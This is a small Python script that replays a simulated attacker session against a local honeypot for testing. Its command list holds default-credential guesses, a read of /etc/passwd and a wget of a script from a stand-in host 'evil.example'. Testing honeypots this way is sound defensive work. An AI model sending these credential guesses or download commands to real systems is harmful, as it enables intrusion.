#!/usr/bin/env python3
"""Simulates an 'attacker' so you can test the honeypot without telnet/netcat."""

import socket
import time

HOST, PORT = "127.0.0.1", 2222
script = ["admin", "admin123", "root", "password", "root", "toor",   # 3 login attempts
          "whoami", "uname -a", "cat /etc/passwd", "wget http://evil.example/x.sh", "exit"]

with socket.create_connection((HOST, PORT), timeout=5) as s:
    for line in script:
        time.sleep(0.4)
        s.settimeout(1)
        try:
            print(s.recv(4096).decode(errors="replace"), end="")
        except socket.timeout:
            pass
        print(f">>> {line}")
        s.sendall((line + "\r\n").encode())
    time.sleep(0.4)
    try:
        print(s.recv(4096).decode(errors="replace"))
    except (socket.timeout, ConnectionError):
        pass